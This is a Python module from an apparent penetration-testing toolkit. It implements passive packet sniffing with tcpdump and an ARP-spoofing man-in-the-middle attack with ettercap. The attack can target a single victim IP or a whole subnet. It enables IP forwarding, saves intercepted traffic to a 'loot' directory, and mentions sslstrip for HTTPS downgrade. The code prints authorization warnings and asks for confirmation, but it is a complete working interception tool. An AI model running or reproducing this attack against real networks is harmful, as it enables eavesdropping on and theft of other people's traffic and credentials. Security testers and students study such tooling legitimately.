"""Post-connection / on-network modules: passive sniffing and ARP-spoof MitM.

Unlike the RF modules these run on a NORMAL (managed) connection — you must
already be associated to the network you are authorized to test. They do not
use monitor mode.
"""
import os
import time
import shutil

from . import ui, config
from .system import run
from .attacks import _popen, _kill


def _loot(name):
    os.makedirs(config.LOOT_DIR, exist_ok=True)
    return str(config.LOOT_DIR / name)


def passive_sniff(mon, channel=None, duration=60):
    """Capture raw frames in monitor mode to a pcap (open-network eavesdropping)."""
    if shutil.which("tcpdump") is None:
        ui.bad("tcpdump not installed — passive sniff unavailable")
        return {"type": "sniff", "captured": False}
    if channel:
        run(["iw", "dev", mon, "set", "channel", str(channel)])
    out = _loot(f"sniff_{time.strftime('%H%M%S')}.pcap")
    ui.action(f"passive capture on {mon}" +
              (f" ch {channel}" if channel else "") + f" → {out}")
    p, log = _popen(["tcpdump", "-i", mon, "-w", out, "-U"], "sniff.log")
    try:
        with ui.Spinner("capturing frames (cleartext visible on open networks)") as sp:
            end = time.time() + duration
            while time.time() < end and p.poll() is None:
                time.sleep(2)
                try:
                    sz = os.path.getsize(out)
                except OSError:
                    sz = 0
                sp.set_label(f"capturing — {sz//1024} KiB written")
    except KeyboardInterrupt:
        ui.warn("capture stopped by user")
    finally:
        _kill(p); log.close()
    ui.good(f"capture saved: {ui.paint(out, ui.C.green)}  (open with Wireshark)")
    return {"type": "sniff", "captured": True, "cap": out}


def _default_gateway():
    rc, out, _ = run(["ip", "route", "show", "default"])
    parts = out.split()
    return parts[2] if "via" in out and len(parts) > 2 else ""


def arp_mitm(args, duration=120):
    """ARP-spoof MitM via ettercap (+ optional dnsspoof). Needs a managed link."""
    if shutil.which("ettercap") is None:
        ui.bad("ettercap not installed — ARP MitM unavailable (run install.sh)")
        return {"type": "mitm", "captured": False}
    ui.warn("ARP MitM reroutes another device's traffic through this host. Run it "
            "ONLY against a device you are authorized to test, on that LAN.")
    iface = args.lan_interface or ui.prompt("managed (connected) interface",
                                            default="wlp2s0")
    gw = _default_gateway() or ui.prompt("gateway IP", default="192.168.1.1")
    victim = ui.prompt("victim IP to MitM (blank = whole subnet — avoid unless scoped)",
                       default="")
    if not ui.confirm(f"ARP-poison {victim or 'ALL hosts'} ↔ {gw} on {iface}?",
                      default=False):
        return {"type": "mitm", "captured": False}
    run(["sysctl", "-w", "net.ipv4.ip_forward=1"])
    tgt1 = f"/{victim}//" if victim else "//"
    cmd = ["ettercap", "-Tq", "-i", iface, "-M", "arp:remote", f"/{gw}//", tgt1,
           "-w", _loot(f"mitm_{time.strftime('%H%M%S')}.pcap")]
    if shutil.which("sslstrip") is None:
        ui.info("sslstrip not installed — HTTPS downgrade not available (HTTPS stays "
                "encrypted; only cleartext/HTTP is readable)")
    ui.action("starting ettercap ARP MitM (Ctrl-C to stop)")
    p, log = _popen(cmd, "mitm.log")
    try:
        with ui.Spinner("MitM active — relaying + logging traffic"):
            end = time.time() + duration
            while time.time() < end and p.poll() is None:
                time.sleep(2)
    except KeyboardInterrupt:
        ui.warn("MitM stopped by user")
    finally:
        _kill(p); log.close()
        run(["sysctl", "-w", "net.ipv4.ip_forward=0"])
    ui.good("MitM ended — ettercap restores ARP tables; pcap saved to loot dir")
    return {"type": "mitm", "captured": False}
